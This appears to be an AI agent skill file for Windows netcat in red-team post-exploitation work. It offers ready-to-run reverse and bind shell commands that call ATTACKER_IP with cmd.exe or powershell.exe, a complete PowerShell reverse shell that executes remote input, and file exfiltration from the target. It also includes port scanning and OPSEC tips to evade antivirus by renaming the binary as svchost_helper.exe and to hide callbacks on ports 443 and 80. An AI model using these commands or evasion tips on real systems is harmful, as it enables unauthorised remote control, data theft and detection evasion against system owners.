---
name: "netcat-shell"
description: "Establish reverse/bind shells, port forward, and transfer files using nc64.exe (Netcat for Windows)."
tags: ["red-team", "shell", "post-exploitation", "network"]
---
# netcat-shell
Swiss-army knife for TCP/UDP connections — reverse shells, bind shells, port forwarding, file transfer, and banner grabbing. nc64.exe is the Windows 64-bit netcat binary.

## When to use
- "Get a reverse shell" / "bind shell" / "catch a callback" / "transfer file"
- Setting up a listener to catch reverse shells from exploits
- Establishing a simple shell without full C2 setup
- File transfer between attacker and target
- Port scanning or service banner grabbing
- Testing firewall egress rules

## Prerequisites
- Binary: `D:\GoBag\09_SOFTWARE\Security_Tools\nc64.exe`
- No admin required for most operations (binding to ports <1024 requires admin)
- ⚠️ nc64.exe is signatured by many AV — rename or obfuscate
- Windows firewall may block inbound connections for bind shells

## Core commands

```powershell
# Set path
$nc = "D:\GoBag\09_SOFTWARE\Security_Tools\nc64.exe"

# --- LISTENERS (attacker side) ---

# Listen for reverse shell on port 4444
& $nc -lvnp 4444

# Listen and log all data
& $nc -lvnp 4444 | Tee-Object C:\temp\nc_session.log

# --- REVERSE SHELL (target side — run on compromised host) ---

# Windows reverse shell (cmd.exe callback)
# On target:
& $nc ATTACKER_IP 4444 -e cmd.exe

# Windows reverse shell (PowerShell callback)
# On target:
& $nc ATTACKER_IP 4444 -e powershell.exe

# --- BIND SHELL (target side — target listens, attacker connects) ---

# On target: bind cmd.exe to port 4444
& $nc -lvnp 4444 -e cmd.exe

# On attacker: connect to bind shell
& $nc TARGET_IP 4444

# --- POWERSHELL REVERSE SHELL (no nc needed on target) ---
# Use when nc isn't on target — pure PowerShell reverse shell
# (run on target, catch with nc listener on attacker)

$ps_rev_shell = @'
$client = New-Object System.Net.Sockets.TCPClient("ATTACKER_IP", 4444)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i)
    $sendback = (iex $data 2>&1 | Out-String)
    $sendback2 = $sendback + "PS " + (pwd).Path + "> "
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte,0,$sendbyte.Length)
    $stream.Flush()
}
$client.Close()
'@

# --- FILE TRANSFER ---

# Send file from attacker to target:
# Attacker (sender):
& $nc -lvnp 4444 < C:\temp\tool.exe

# Target (receiver):
& $nc ATTACKER_IP 4444 > C:\Windows\Temp\tool.exe

# Send file from target to attacker:
# Attacker (receiver):
& $nc -lvnp 4444 > C:\temp\received_file.txt

# Target (sender):
& $nc ATTACKER_IP 4444 < C:\Users\user\secret.txt

# --- PORT FORWARDING ---

# Relay port 8080 to 192.168.1.100:80 (simple relay)
# Attacker side: listen on 8080, forward to internal host
# (nc doesn't natively forward — use socat or PowerShell for proper forwarding)

# --- PORT SCANNING (no nmap available) ---

# Scan ports 20-1024 on target
1..1024 | ForEach-Object { & $nc -zv -w 1 TARGET_IP $_ 2>&1 } | Select-String "succeeded"

# --- BANNER GRABBING ---

# Grab service banner
echo "" | & $nc -w 3 TARGET_IP 80
echo "HEAD / HTTP/1.0`r`n`r`n" | & $nc -w 3 TARGET_IP 80

# --- UPGRADE SHELL TO PSEUDO-TTY (Linux targets) ---
# After catching Linux reverse shell via nc:
# python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z → stty raw -echo; fg → reset
# export TERM=xterm
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\nc64.exe`

## OPSEC notes
- nc64.exe binary name is instantly flagged — rename to something benign (e.g., `svchost_helper.exe`)
- Reverse shells are stealthier than bind shells (outbound traffic vs inbound listener)
- Use port 443 or 80 for callbacks to blend with HTTPS/HTTP traffic
- nc sessions are unencrypted — visible in plaintext if network is monitored
- For encrypted shells, use ncat (nmap's nc) with `--ssl` or switch to Sliver/Meterpreter
- Windows firewall will block bind shell by default — use reverse shell pattern

## Keychain keys needed
- None

## Related skills
- sliver-c2
- metasploit-api
- impacket-suite
- peass-privesc
